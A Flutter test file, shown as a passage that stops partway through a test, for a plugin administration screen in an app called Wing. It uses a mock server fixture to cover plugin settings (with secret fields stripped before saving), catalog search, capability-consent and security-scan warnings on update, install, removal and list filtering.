import 'dart:async';
import 'dart:io';
import 'dart:ui' as ui;

import 'package:flutter/material.dart';
import 'package:flutter/rendering.dart';
import 'package:flutter/services.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:wing/core/models/connection.dart';
import 'package:wing/core/models/hermes_profile.dart';
import 'package:wing/core/models/profile_plugins.dart';
import 'package:wing/core/models/wing_plugin.dart';
import 'package:wing/core/screens/administration/admin_plugin_detail_page.dart';
import 'package:wing/core/screens/administration/admin_plugins_page.dart';
import 'package:wing/core/services/profile_plugins_session.dart';
import 'package:wing/core/services/server_connection_status.dart';
import 'package:wing/core/services/ws_client.dart';
import 'package:wing/core/theme/wing_theme.dart';
import 'package:wing/core/widgets/selection_viewport.dart';
import 'package:wing/core/widgets/server_connection_label.dart';
import 'package:wing/core/widgets/studio_form_actions.dart';
import 'package:wing/core/widgets/studio_loading.dart';
import 'package:wing/core/widgets/studio_operation_banner.dart';
import 'support/pull_refresh_helper.dart';
import 'package:wing/core/widgets/wing_plugin_settings_card.dart';
import 'package:wing/core/widgets/workspace_picker.dart';
import 'package:wing/core/widgets/workspace_profile_navigation.dart';

import 'support/administration_fixture.dart';
import 'support/form_family_capture.dart';

class _FullPluginsFixture {
  final http = AdministrationFixture();
  final rpcCalls = <Map<String, dynamic>>[];
  int catalogFetches = 0;
  bool autoApply = false;
  bool updateNeedsConsent = false;
  String? scanBlockedVerdict;
  String? installScanBlockedMessage;
  Completer<void>? holdForcedInstall;
  Completer<void>? holdUpdate;
  Map<String, dynamic>? updateResponseOverride;
  String? updateError;
  Completer<void>? holdRemove;
  String? removeError;
  List<Map<String, dynamic>> installLiveSkills = const [];
  bool installPortable = false;
  final Set<String> disabledSkills = <String>{};
  final List<Map<String, dynamic>> skillToggleCalls = [];
  final Map<String, String> skillFiles = <String, String>{};
  bool clearedMemoryOnRemove = false;
  bool inspectDesktopHalf = true;
  bool inspectOk = true;
  bool failList = false;
  bool failAutoUpdate = false;
  Completer<void>? holdList;
  Completer<void>? holdAutoUpdate;
  Completer<void>? holdCatalog;
  List<Map<String, dynamic>> catalogEntries = [];

  final List<Map<String, dynamic>> installed = [
    {
      'key': 'meshy',
      'name': 'meshy',
      'source': 'user',
      'description': '3D asset generation plugin',
      'status': 'enabled',
      'version': '1.2.0',
      'portable': true,
      'install_dir': '/home/hermes/.hermes/plugins/meshy',
      'has_desktop_half': true,
      'catalog_name': 'meshy-3d',
      'catalog_tier': 'verified',
      'installed_sha': '1111111aaaaaaa',
      'catalog_sha': '2222222bbbbbbb',
      'catalog_version': '1.3.0',
      'update_available': true,
      'servers': [
        {
          'name': 'meshy-mcp',
          'state': 'connected',
          'sentence': 'Connected with 4 tools.',
        },
      ],
      'tools': ['meshy_generate', 'meshy_status'],
      'settings_schema': [
        {
          'key': 'endpoint',
          'type': 'string',
          'label': 'API Endpoint',
          'description': 'Base endpoint URL',
          'required': true,
          'value': 'https://api.meshy.ai',
        },
        {
          'key': 'max_retries',
          'type': 'number',
          'label': 'Max Retries',
          'description': 'Retry budget',
          'required': false,
          'value': 3,
        },
        {
          'key': 'high_quality',
          'type': 'boolean',
          'label': 'High Quality',
          'description': 'Prefer high poly meshes',
          'required': false,
          'value': false,
        },
        {
          'key': 'format',
          'type': 'enum',
          'label': 'Output Format',
          'description': 'Mesh format',
          'required': true,
          'value': 'glb',
          'choices': ['glb', 'fbx', 'obj'],
        },
        {
          'key': 'extra_headers',
          'type': 'json',
          'label': 'Extra Headers',
          'description': 'Additional JSON headers',
          'required': false,
          'value': {'X-Mode': 'fast'},
        },
        {
          'key': 'api_key',
          'type': 'secret',
          'label': 'Meshy API Key',
          'description': 'Stored only in .env',
          'required': true,
          'env': 'MESHY_API_KEY',
          'has_value': true,
        },
        {
          'key': 'webhook_secret',
          'type': 'secret',
          'label': 'Webhook Secret',
          'description': 'Optional signing secret',
          'required': false,
          'env': 'MESHY_WEBHOOK_SECRET',
          'has_value': false,
        },
      ],
    },
    {
      'key': 'wing',
      'name': 'wing',
      'source': 'bundled',
      'description': 'Wing Companion',
      'status': 'enabled',
      'version': '0.6.0',
      'catalog_name': 'wing-companion',
    },
  ];

  _FullPluginsFixture() {
    catalogEntries = [
      {
        'name': 'obsidian-notes',
        'title': 'Obsidian Notes',
        'repo': 'https://github.com/example/hermes-obsidian',
        'sha': 'abcdef1234567890abcdef1234567890abcdef12',
        'description': 'Search and edit Obsidian vaults.',
        'tier': 'verified',
        'subdir': '',
        'platforms': ['linux', 'macos'],
        'version': '2.1.0',
        'installed': false,
        'known_issues': ['Large vaults may take 5s on first index.'],
        'capabilities': {
          'requires_env': ['OBSIDIAN_VAULT_PATH'],
        },
      },
      {
        'name': 'meshy-3d',
        'title': 'Meshy 3D',
        'repo': 'https://github.com/example/meshy',
        'sha': '2222222bbbbbbb2222222bbbbbbb2222222bbbbb',
        'description': 'Generate 3D meshes.',
        'tier': 'verified',
        'subdir': '',
        'platforms': [],
        'version': '1.3.0',
        'installed': true,
        'installed_sha': '1111111aaaaaaa',
        'update_available': true,
      },
    ];

    http.override = (method, path, query, body) async {
      if (path == 'profiles') {
        return {
          'profiles': [
            {'name': 'work', 'is_default': false, 'display_name': 'Work'},
          ],
        };
      }
      if (path == 'profiles/active') {
        return {'current': 'work', 'active': 'work'};
      }
      if (path == 'dashboard/plugins/catalog') {
        catalogFetches++;
        if (holdCatalog != null) {
          await holdCatalog!.future;
        }
        return {
          'entries': catalogEntries,
          'removed': [],
          'generated_at': '2026-12-10T12:00:00Z',
        };
      }
      if (path == 'config') {
        return {
          'skills': {'disabled': disabledSkills.toList()},
        };
      }
      if (path == 'skills') {
        return {
          'data': [
            {
              'name': 'gitea-delegation',
              'description': 'Local copy',
              'provenance': 'agent',
              'usage': 1,
              'enabled': true,
              'locked': false,
            },
          ],
        };
      }
      if (path == 'skills/toggle' && method == 'PUT') {
        final name = body?['name'] as String;
        final enabled = body?['enabled'] as bool;
        skillToggleCalls.add({'name': name, 'enabled': enabled});
        if (enabled) {
          disabledSkills.remove(name);
        } else {
          disabledSkills.add(name);
        }
        return {'ok': true, 'name': name, 'enabled': enabled};
      }
      if (path == 'fs/list') {
        final dirPath = (query['path'] ?? '').replaceAll(RegExp(r'/+$'), '');
        final prefix = '$dirPath/';
        final seen = <String, bool>{};
        for (final key in skillFiles.keys) {
          if (!key.startsWith(prefix)) continue;
          final rest = key.substring(prefix.length);
          final slash = rest.indexOf('/');
          final name = slash == -1 ? rest : rest.substring(0, slash);
          seen[name] = slash != -1;
        }
        return {
          'entries': [
            for (final entry in seen.entries)
              {
                'name': entry.key,
                'path': '$prefix${entry.key}',
                'isDirectory': entry.value,
              },
          ],
        };
      }
      if (path == 'fs/read-text') {
        final filePath = query['path'] ?? '';
        final text = skillFiles[filePath];
        if (text != null) {
          return {
            'binary': false,
            'truncated': false,
            'path': filePath,
            'text': text,
          };
        }
        throw StateError('Missing fixture file: $filePath');
      }
      throw StateError('Unexpected HTTP $method $path');
    };

    http.rpcOverride = (method, params) async {
      expect(method, 'plugins.manage');
      rpcCalls.add({...params});
      final action = params['action'];
      if (action == 'list') {
        if (holdList != null) {
          await holdList!.future;
        }
        if (failList) {
          throw StateError('Plugin list unavailable');
        }
        return {'plugins': installed};
      }
      if (action == 'auto_update') {
        if (!params.containsKey('enable') && holdAutoUpdate != null) {
          await holdAutoUpdate!.future;
        }
        if (failAutoUpdate) {
          throw StateError('Auto-update unsupported');
        }
        if (params.containsKey('enable')) {
          autoApply = params['enable'] as bool;
        }
        return {'auto_apply': autoApply, 'check_hours': 12};
      }
      if (action == 'toggle') {
        final target = installed.firstWhere((p) => p['key'] == params['key']);
        target['status'] = params['enable'] == true ? 'enabled' : 'disabled';
        return {
          'ok': true,
          'name': params['key'],
          'unchanged': false,
          'restart_required': false,
          'gateway_reloaded': true,
          'activation': {
            'name': target['name'],
            'key': target['key'],
            'activated_now': {
              'gateway_commands': ['/meshy'],
            },
            'live_now': {
              'mcp_servers': [
                {
                  'name': 'meshy-mcp',
                  'connected': true,
                  'tools': ['meshy_generate'],
                },
              ],
              'skills': [
                {'name': 'meshy:render', 'description': 'Render asset'},
              ],
            },
            'deferred': {
              'tools': ['meshy_python_helper'],
              'prompt': ['meshy_guidance'],
            },
            'missing_dependencies': <String>[],
            'missing_in': <String>[],
          },
        };
      }
      if (action == 'settings') {
        final target = installed.firstWhere((p) => p['key'] == params['key']);
        final values = params['values'] as Map;
        for (final field in target['settings_schema'] as List) {
          final map = field as Map;
          if (values.containsKey(map['key'])) {
            map['value'] = values[map['key']];
          }
        }
        return {
          'ok': true,
          'name': params['key'],
          'written': values.keys.toList(),
        };
      }
      if (action == 'update') {
        if (holdUpdate != null) {
          await holdUpdate!.future;
        }
        if (updateError != null) {
          return {'ok': false, 'error': updateError};
        }
        if (updateResponseOverride != null) {
          final response = Map<String, dynamic>.from(updateResponseOverride!);
          final target = installed.firstWhere(
            (p) => p['key'] == params['name'] || p['name'] == params['name'],
          );
          if (response['ok'] == true && response['unchanged'] != true) {
            target['version'] = '1.3.0';
            target['installed_sha'] = '2222222bbbbbbb';
            target['update_available'] = false;
          }
          return response;
        }
        if (updateNeedsConsent && params['accept_capabilities'] != true) {
          return {
            'ok': false,
            'name': params['name'],
            'sha': '2222222bbbbbbb',
            'consent_required': true,
            'delta': {
              'provides_tools': ['meshy_rig'],
            },
            'delta_lines': ['Adds tool: meshy_rig'],
          };
        }
        if (scanBlockedVerdict != null && params['force'] != true) {
          return {
            'ok': false,
            'name': params['name'],
            'sha': '2222222bbbbbbb',
            'scan_blocked': true,
            'scan_verdict': scanBlockedVerdict,
            'scan_findings': [
              {
                'pattern_id': 'subprocess_shell',
                'severity': 'medium',
                'category': 'shell',
                'file': 'plugin.py',
                'line': 42,
                'description': 'Invokes subprocess with shell=True',
              },
            ],
          };
        }
        final target = installed.firstWhere(
          (p) => p['key'] == params['name'] || p['name'] == params['name'],
        );
        target['version'] = '1.3.0';
        target['installed_sha'] = '2222222bbbbbbb';
        target['update_available'] = false;
        return {
          'ok': true,
          'unchanged': false,
          'name': params['name'],
          'sha': '2222222bbbbbbb',
          'gateway_reloaded': true,
          'restart_required': true,
          'activation': {
            'name': params['name'],
            'key': target['key'],
            'activated_now': {'hooks': ['on_asset']},
            'deferred': {'tools': ['meshy_rig']},
            'missing_dependencies': ['trimesh'],
            'missing_in': ['gateway'],
          },
        };
      }
      if (action == 'remove') {
        if (holdRemove != null) {
          await holdRemove!.future;
        }
        if (removeError != null) {
          return {'ok': false, 'error': removeError};
        }
        installed.removeWhere(
          (p) => p['key'] == params['name'] || p['name'] == params['name'],
        );
        return {
          'ok': true,
          'name': params['name'],
          'cleared_memory_provider': clearedMemoryOnRemove,
        };
      }
      if (action == 'inspect') {
        if (!inspectOk) {
          return {'ok': false, 'error': 'Repository could not be cloned'};
        }
        return {
          'ok': true,
          'agent': true,
          'desktop': inspectDesktopHalf,
          'agent_name': params['catalog_name'] ?? 'custom-plugin',
          'desktop_name': inspectDesktopHalf ? 'obsidian-ui' : null,
          'sha': 'abcdef1234567890abcdef1234567890abcdef12',
          'warnings': ['Requests network access to vault sync'],
          'insecure': false,
        };
      }
      if (action == 'install') {
        if (installScanBlockedMessage != null && params['force'] != true) {
          throw JsonRpcError(
            'plugins.manage',
            installScanBlockedMessage!,
            code: 5026,
          );
        }
        if (params['force'] == true && holdForcedInstall != null) {
          await holdForcedInstall!.future;
        }
        final name = (params['catalog_name'] as String?) ?? 'custom-plugin';
        installed.add({
          'key': name,
          'name': name,
          'source': params['repo'] != null ? 'git' : 'user',
          'description': 'Newly installed plugin',
          'status': 'enabled',
          'version': '2.1.0',
          'portable': installPortable,
          'install_dir': '/home/hermes/.hermes/plugins/$name',
          'catalog_name': params['catalog_name'],
          'installed_sha': params['inspected_sha'],
          'installed_source': params['repo'],
        });
        return {
          'ok': true,
          'plugin_name': name,
          'enabled': true,
          'gateway_reloaded': true,
          'restart_required': false,
          'missing_env': ['OBSIDIAN_VAULT_PATH'],
          'known_issues': ['Large vaults may take 5s on first index.'],
          'warnings': <String>[],
          'activation': {
            'name': name,
            'key': name,
            'activated_now': {'gateway_commands': ['/notes']},
            if (installLiveSkills.isNotEmpty)
              'live_now': {'skills': installLiveSkills},
            'deferred': {'prompt': ['notes_prompt']},
          },
        };
      }
      throw StateError('Unexpected plugins.manage action: $action');
    };
  }
}

void main() {
  setUpAll(loadFormFamilyFonts);

  test('ProfilePlugin decodes legacy minimal rows and rich 1.0.0+536 rows tolerantly', () {
    final legacy = ProfilePlugin.decode({
      'key': 'simple',
      'name': 'Simple',
      'source': 'bundled',
      'description': 'Minimal server row',
      'status': 'enabled',
      'version': '0.1.0',
    });
    expect(legacy.portable, isFalse);
    expect(legacy.installDir, '');
    expect(legacy.hasDesktopHalf, isFalse);
    expect(legacy.servers, isEmpty);
    expect(legacy.settingsSchema, isEmpty);
    expect(legacy.tools, isEmpty);

    final fixture = _FullPluginsFixture();
    final rich = ProfilePlugin.decode(fixture.installed.first);
    expect(rich.portable, isTrue);
    expect(rich.catalogName, 'meshy-3d');
    expect(rich.catalogTier, 'verified');
    expect(rich.hasDesktopHalf, isTrue);
    expect(rich.servers.single.name, 'meshy-mcp');
    expect(rich.servers.single.connected, isTrue);
    expect(rich.tools, ['meshy_generate', 'meshy_status']);
    expect(rich.settingsSchema, hasLength(7));
    // Secret field never carries a value.
    final secret = rich.settingsSchema.firstWhere((f) => f.key == 'api_key');
    expect(secret.isSecret, isTrue);
    expect(secret.env, 'MESHY_API_KEY');
    expect(secret.hasValue, isTrue);
    expect(secret.value, isNull);
  });

  test('ProfilePluginsSession strips secret keys when saving settings', () async {
    final fixture = _FullPluginsFixture();
    final session = ProfilePluginsSession(fixture.http.server.profile('work'));
    addTearDown(session.dispose);

    await session.refresh();
    final meshy = session.state.pluginByKey('meshy')!;
    final saved = await session.saveSettings(meshy, {
      'endpoint': 'https://custom.meshy.ai',
      'max_retries': 5,
      'api_key': 'MUST_NEVER_BE_SENT',
    });
    expect(saved, isTrue);

    final settingsCall = fixture.rpcCalls.singleWhere(
      (c) => c['action'] == 'settings',
    );
    final values = settingsCall['values'] as Map;
    expect(values['endpoint'], 'https://custom.meshy.ai');
    expect(values['max_retries'], 5);
    expect(values.containsKey('api_key'), isFalse);
  });

  test('Market catalog search stays fast across 3,000+ entries and caches reads', () async {
    final fixture = _FullPluginsFixture();
    fixture.catalogEntries = [
      for (var i = 0; i < 3000; i++)
        {
          'name': 'plugin-$i',
          'title': 'Plugin $i',
          'repo': 'https://github.com/example/plugin-$i',
          'sha': '0123456789abcdef0123456789abcdef01234567',
          'description': i == 2450
              ? 'Unique needle astronomy toolkit'
              : 'General plugin number $i',
          'tier': 'community',
          'subdir': '',
          'platforms': [],
        },
    ];
    final session = ProfilePluginsSession(fixture.http.server.profile('work'));
    addTearDown(session.dispose);

    await session.loadCatalog();
    await session.loadCatalog(); // Should hit cache!
    expect(fixture.catalogFetches, 1);
    expect(session.state.catalog, hasLength(3000));

    final matches = session.searchCatalog('astronomy');
    expect(matches, hasLength(1));
    expect(matches.single.name, 'plugin-2450');

    await session.loadCatalog(forceRefresh: true);
    expect(fixture.catalogFetches, 2);
  });

  testWidgets(
    'Detail page renders provenance, schema settings (excluding secrets), activation receipt, consent/scan update, and remove',
    (tester) async {
      final fixture = _FullPluginsFixture()
        ..updateNeedsConsent = true
        ..clearedMemoryOnRemove = true;

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.light),
          home: AdminPluginsPage(
            createSession: () =>
                ProfilePluginsSession(fixture.http.server.profile('work')),
          ),
        ),
      );
      await tester.pumpAndSettle();

      // Toggle auto-update switch on Installed tab.
      final listScrollable = find.byType(Scrollable).first;
      await tester.scrollUntilVisible(
        find.byKey(const ValueKey('plugins-auto-update-switch')),
        200,
        scrollable: listScrollable,
      );
      await tester.ensureVisible(
        find.byKey(const ValueKey('plugins-auto-update-switch')),
      );
      await tester.pumpAndSettle();
      await tester.tap(find.byKey(const ValueKey('plugins-auto-update-switch')));
      await tester.pumpAndSettle();
      expect(fixture.autoApply, isTrue);

      // Open Wing plugin detail -> no remove button when bundled, no redundant Wing Companion redirect.
      await tester.scrollUntilVisible(
        find.byKey(const ValueKey('plugin-row-wing')),
        200,
        scrollable: listScrollable,
      );
      await tester.ensureVisible(find.byKey(const ValueKey('plugin-row-wing')));
      await tester.pumpAndSettle();
      await tester.tap(find.byKey(const ValueKey('plugin-row-wing')));
      await tester.pumpAndSettle();
      expect(find.byTooltip('Remove plugin'), findsNothing);
      expect(
        find.text('Manage Wing plugin releases and interactive cards across all profiles'),
        findsNothing,
      );
      await tester.pageBack();
      await tester.pumpAndSettle();

      // Open user plugin 'meshy' detail page.
      await tester.scrollUntilVisible(
        find.byKey(const ValueKey('plugin-row-meshy')),
        -200,
        scrollable: listScrollable,
      );
      await tester.ensureVisible(
        find.byKey(const ValueKey('plugin-row-meshy')),
      );
      await tester.pumpAndSettle();
      await tester.tap(find.byKey(const ValueKey('plugin-row-meshy')));
      await tester.pumpAndSettle();

      // Provenance, MCP servers, tools, and secret badges render.
      final detailScrollable = find
          .descendant(
            of: find.byType(ListView),
            matching: find.byType(Scrollable),
          )
          .first;
      expect(find.byKey(const ValueKey('plugin-detail-update-row')), findsOneWidget);
      await tester.scrollUntilVisible(
        find.text('verified'),
        120,
        scrollable: detailScrollable,
      );
      expect(find.text('verified'), findsOneWidget);
      await tester.scrollUntilVisible(
        find.text('meshy-mcp'),
        120,
        scrollable: detailScrollable,
      );
      expect(find.text('meshy-mcp'), findsOneWidget);
      await tester.scrollUntilVisible(
        find.text('meshy_generate'),
        120,
        scrollable: detailScrollable,
      );
      expect(find.text('meshy_generate'), findsOneWidget);

      await tester.scrollUntilVisible(
        find.text('Set in .env'),
        200,
        scrollable: detailScrollable,
      );
      expect(find.text('Set in .env'), findsOneWidget);
      expect(find.text('Not set'), findsOneWidget);
      expect(find.text('Environment variable: MESHY_API_KEY'), findsOneWidget);

      // All TextFields wrapped in SelectionViewport.
      for (final element in find.byType(TextField).evaluate()) {
        expect(
          find.ancestor(
            of: find.byWidget(element.widget),
            matching: find.byType(SelectionViewport),
          ),
          findsWidgets,
        );
      }

      // Edit string + enum settings and save with icon-only Save button.
      await tester.scrollUntilVisible(
        find.byKey(const ValueKey('plugin-setting-endpoint')),
        -200,
        scrollable: detailScrollable,
      );
      await tester.enterText(
        find.byKey(const ValueKey('plugin-setting-endpoint')),
        'https://eu.meshy.ai',
      );
      await tester.pumpAndSettle();
      await tester.scrollUntilVisible(
        find.text('fbx'),
        200,
        scrollable: detailScrollable,
      );
      await tester.tap(find.text('fbx'));
      await tester.pumpAndSettle();

      await tester.scrollUntilVisible(
        find.byTooltip('Save settings'),
        200,
        scrollable: detailScrollable,
      );
      await tester.tap(find.byTooltip('Save settings'));
      await tester.pumpAndSettle();

      final settingsCall = fixture.rpcCalls.singleWhere(
        (c) => c['action'] == 'settings',
      );
      final values = settingsCall['values'] as Map;
      expect(values['endpoint'], 'https://eu.meshy.ai');
      expect(values['format'], 'fbx');
      expect(values.containsKey('api_key'), isFalse);
      expect(values.containsKey('webhook_secret'), isFalse);

      // Trigger individual update via in-page Update available row -> capability consent dialog appears.
      await tester.scrollUntilVisible(
        find.byKey(const ValueKey('plugin-detail-update-row')),
        -300,
        scrollable: detailScrollable,
      );
      await tester.tap(find.byKey(const ValueKey('plugin-detail-update-row')));
      await tester.pumpAndSettle();
      expect(find.text('Review new capabilities'), findsOneWidget);
      expect(find.text('• Adds tool: meshy_rig'), findsOneWidget);

      // Approve capabilities -> updates and shows honest split activation receipt!
      await tester.tap(find.byTooltip('Accept capabilities and update'));
      await tester.pumpAndSettle();
      expect(
        fixture.rpcCalls.where(
          (c) => c['action'] == 'update' && c['accept_capabilities'] == true,
        ),
        hasLength(1),
      );
      await tester.scrollUntilVisible(
        find.byKey(const ValueKey('plugin-activation-receipt')),
        -300,
        scrollable: detailScrollable,
      );
      expect(find.text('Live now'), findsOneWidget);
      expect(find.text('Next session'), findsOneWidget);
      expect(find.text('Needs restart'), findsOneWidget);
      expect(find.textContaining('trimesh'), findsOneWidget);

      // Trigger scan_blocked (caution) on a subsequent update via in-page update row.
      fixture.installed.firstWhere(
        (r) => r['key'] == 'meshy',
      )['update_available'] = true;
      fixture
        ..updateNeedsConsent = false
        ..scanBlockedVerdict = 'caution';
      await pullToRefresh(tester, settle: true);
      await tester.tap(find.byKey(const ValueKey('plugin-detail-update-row')));
      await tester.pumpAndSettle();
      expect(find.text('Security scan caution'), findsOneWidget);
      expect(find.textContaining('plugin.py:42'), findsOneWidget);
      await tester.tap(find.byTooltip('Apply update anyway'));
      await tester.pumpAndSettle();
      expect(
        fixture.rpcCalls.where(
          (c) => c['action'] == 'update' && c['force'] == true,
        ),
        hasLength(1),
      );

      // Remove plugin -> single tap opens Remove mode with current profile selected,
      // confirms explicitly, and surfaces cleared_memory_provider notice.
      await tester.tap(find.byTooltip('Remove plugin'));
      await tester.pumpAndSettle();
      expect(find.text('Remove meshy'), findsOneWidget);
      expect(find.text('1 of 1 selected'), findsOneWidget);
      await tester.tap(find.byKey(const ValueKey('plugin-remove-confirm')));
      await tester.pumpAndSettle();
      await tester.tap(
        find.byKey(const ValueKey('plugin-remove-dialog-confirm')),
      );
      await tester.pumpAndSettle();
      expect(
        find.text('Active memory provider cleared on 1 profile.'),
        findsOneWidget,
      );
      await tester.tap(find.byKey(const ValueKey('plugin-deploy-close')));
      await tester.pumpAndSettle();
      await tester.pageBack();
      await tester.pumpAndSettle();
      expect(find.byKey(const ValueKey('plugin-row-meshy')), findsNothing);

      expect(tester.takeException(), isNull);
      await tester.pumpWidget(const SizedBox.shrink());
      fixture.http.server.close();
    },
  );

  testWidgets(
    'Market tab searches catalog, inspects commit SHA (skipping desktop half on Android), and installs agent half',
    (tester) async {
      final fixture = _FullPluginsFixture();

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.dark),
          home: AdminPluginsPage(
            createSession: () =>
                ProfilePluginsSession(fixture.http.server.profile('work')),
          ),
        ),
      );
      await tester.pumpAndSettle();

      // Switch to Market tab.
      await tester.tap(find.text('Market'));
      await tester.pumpAndSettle();
      expect(fixture.catalogFetches, 1);
      expect(find.text('Obsidian Notes'), findsOneWidget);

      // Search locally.
      await tester.enterText(
        find.byKey(const ValueKey('plugin-market-search')),
        'obsidian',
      );
      await tester.pumpAndSettle();
      expect(find.text('Obsidian Notes'), findsOneWidget);
      expect(find.text('Meshy 3D'), findsNothing);

      // Tap catalog entry -> runs inspect first, shows commit SHA & desktop skipped note!
      await tester.tap(find.byKey(const ValueKey('catalog-entry-obsidian-notes')));
      await tester.pumpAndSettle();
      expect(
        find.text('abcdef1234567890abcdef1234567890abcdef12'),
        findsOneWidget,
      );
      expect(
        find.textContaining('Desktop UI half (obsidian-ui) is skipped on Android'),
        findsOneWidget,
      );

      // Single tap on Install -> opens multi-profile deploy with current profile selected.
      await tester.tap(find.byTooltip('Install plugin'));
      await tester.pumpAndSettle();
      expect(find.text('Deploy obsidian-notes'), findsOneWidget);
      expect(find.text('1 of 1 selected'), findsOneWidget);

      // Confirm deploy -> calls install with inspected_sha (never install_desktop!).
      await tester.tap(find.byKey(const ValueKey('plugin-deploy-confirm')));
      await tester.pumpAndSettle();

      final installCall = fixture.rpcCalls.singleWhere(
        (c) => c['action'] == 'install',
      );
      expect(installCall['catalog_name'], 'obsidian-notes');
      expect(
        installCall['inspected_sha'],
        'abcdef1234567890abcdef1234567890abcdef12',
      );
      expect(installCall['enable'], isTrue);
      expect(
        fixture.rpcCalls.where((c) => c['action'] == 'install_desktop'),
        isEmpty,
      );
      expect(find.text('Deployed to 1 profile'), findsOneWidget);

      expect(tester.takeException(), isNull);
      await tester.pumpWidget(const SizedBox.shrink());
      fixture.http.server.close();
    },
  );

  testWidgets(
    'Installed tab exposes Git URL install and actionable empty state across themes and enlarged text',
    (tester) async {
      for (final dark in [false, true]) {
        tester.view.physicalSize = const Size(320, 740);
        tester.view.devicePixelRatio = 1;
        tester.platformDispatcher.textScaleFactorTestValue = 2.0;
        addTearDown(tester.view.reset);
        addTearDown(tester.platformDispatcher.clearTextScaleFactorTestValue);

        final fixture = _FullPluginsFixture();
        fixture.installed.clear();

        await tester.pumpWidget(
          MaterialApp(
            theme: wingTheme(dark ? Brightness.dark : Brightness.light),
            home: AdminPluginsPage(
              createSession: () =>
                  ProfilePluginsSession(fixture.http.server.profile('work')),
            ),
          ),
        );
        await tester.pumpAndSettle();

        expect(find.byTooltip('Install plugin from Git URL'), findsOneWidget);
        expect(find.text('Wing companion plugin'), findsNothing);

        await tester.scrollUntilVisible(
          find.text('Browse plugin Market'),
          200,
          scrollable: find.byType(Scrollable).first,
        );
        expect(find.text('Browse plugin Market'), findsOneWidget);
        await tester.scrollUntilVisible(
          find.text('Install from Git URL'),
          200,
          scrollable: find.byType(Scrollable).first,
        );
        expect(find.text('Install from Git URL'), findsOneWidget);

        await tester.scrollUntilVisible(
          find.text('Browse plugin Market'),
          -200,
          scrollable: find.byType(Scrollable).first,
        );
        await tester.ensureVisible(find.text('Browse plugin Market'));
        await tester.pumpAndSettle();
        await tester.tap(find.text('Browse plugin Market'));
        await tester.pumpAndSettle();
        expect(fixture.catalogFetches, 1);
        expect(find.text('Obsidian Notes'), findsOneWidget);

        expect(tester.takeException(), isNull);
        await tester.pumpWidget(const SizedBox.shrink());
        fixture.http.server.close();
      }
    },
  );

  testWidgets(
    'Installed tab groups custom above collapsible bundled plugins, clamps multiline descriptions, and filters by search/chips in light and dark at 2.0x text',
    (tester) async {
      for (final (dark, width, scale) in [
        (false, 390.0, 1.0),
        (true, 320.0, 2.0),
      ]) {
        tester.view.physicalSize = Size(width, 844);
        tester.view.devicePixelRatio = 1;
        tester.platformDispatcher.textScaleFactorTestValue = scale;
        addTearDown(tester.view.reset);
        addTearDown(tester.platformDispatcher.clearTextScaleFactorTestValue);

        final fixture = _FullPluginsFixture();
        // Add 24 more bundled plugins (25 bundled + 1 custom = 26 total)
        // including a long multiline description like a2a-platform.
        fixture.installed.add({
          'key': 'a2a-platform',
          'name': 'a2a-platform',
          'source': 'bundled',
          'description':
              'A2A protocol v1.0 support.\nOUTBOUND (client tools): a2a_discover.\nINBOUND: /.well-known/agent-card.json.\nSecurity is on by default.',
          'status': 'enabled',
          'version': '1.0.0',
        });
        for (var i = 1; i <= 23; i++) {
          fixture.installed.add({
            'key': 'bundled-extra-$i',
            'name': 'bundled-extra-$i',
            'source': 'bundled',
            'description': 'Bundled helper plugin $i',
            'status': 'disabled',
            'version': '1.0.0',
          });
        }

        await tester.pumpWidget(
          MaterialApp(
            theme: wingTheme(dark ? Brightness.dark : Brightness.light),
            home: AdminPluginsPage(
              createSession: () =>
                  ProfilePluginsSession(fixture.http.server.profile('work')),
            ),
          ),
        );
        await tester.pumpAndSettle();

        // Custom section + utility controls appear before the collapsed Bundled section.
        final listScrollable = find.byType(Scrollable).first;
        await tester.scrollUntilVisible(
          find.text('Installed by you'),
          200,
          scrollable: listScrollable,
        );
        expect(find.text('Installed by you'), findsOneWidget);
        await tester.scrollUntilVisible(
          find.byKey(const ValueKey('plugin-row-meshy')),
          200,
          scrollable: listScrollable,
        );
        expect(find.byKey(const ValueKey('plugin-row-meshy')), findsOneWidget);
        await tester.scrollUntilVisible(
          find.byKey(const ValueKey('plugins-bundled-toggle')),
          200,
          scrollable: listScrollable,
        );
        expect(
          find.byKey(const ValueKey('plugins-bundled-toggle')),
          findsOneWidget,
        );
        // Bundled > 8 starts collapsed.
        expect(
          find.byKey(const ValueKey('plugin-row-a2a-platform')),
          findsNothing,
        );

        // Expand Bundled section and check multiline description is clamped to 2 lines.
        await tester.ensureVisible(
          find.byKey(const ValueKey('plugins-bundled-toggle')),
        );
        await tester.pumpAndSettle();
        await tester.tap(find.byKey(const ValueKey('plugins-bundled-toggle')));
        await tester.pumpAndSettle();

        await tester.scrollUntilVisible(
          find.byKey(const ValueKey('plugin-row-a2a-platform')),
          200,
          scrollable: find.byType(Scrollable).first,
        );
        expect(
          find.byKey(const ValueKey('plugin-row-a2a-platform')),
          findsOneWidget,
        );
        final descWidget = tester.widget<Text>(
          find.descendant(
            of: find.byKey(const ValueKey('plugin-row-a2a-platform')),
            matching: find.textContaining('A2A protocol v1.0 support.'),
          ),
        );
        expect(descWidget.maxLines, 2);
        expect(descWidget.overflow, TextOverflow.ellipsis);
        expect(descWidget.data, isNot(contains('\n')));

        // Search auto-filters and surfaces matching bundled plugin immediately.
        await tester.scrollUntilVisible(
          find.byKey(const ValueKey('plugin-installed-search')),
          -300,
          scrollable: find.byType(Scrollable).first,
        );
        await tester.ensureVisible(
          find.byKey(const ValueKey('plugin-installed-search')),
        );
        await tester.pumpAndSettle();
        await tester.enterText(
          find.byKey(const ValueKey('plugin-installed-search')),
          'a2a',
        );
        await tester.pumpAndSettle();
        await tester.scrollUntilVisible(
          find.byKey(const ValueKey('plugin-row-a2a-platform')),
          200,
          scrollable: listScrollable,
        );
        expect(
          find.byKey(const ValueKey('plugin-row-a2a-platform')),
          findsOneWidget,
        );
        expect(find.byKey(const ValueKey('plugin-row-meshy')), findsNothing);

        // Clear search and test Updates filter chip.
        await tester.scrollUntilVisible(
          find.byTooltip('Clear search'),
          -200,
          scrollable: listScrollable,
        );
        await tester.ensureVisible(find.byTooltip('Clear search'));
        await tester.pumpAndSettle();
        await tester.tap(find.byTooltip('Clear search'));
        await tester.pumpAndSettle();
        await tester.ensureVisible(
          find.byKey(const ValueKey('plugins-filter-updates')),
        );
        await tester.pumpAndSettle();
        await tester.tap(find.byKey(const ValueKey('plugins-filter-updates')));
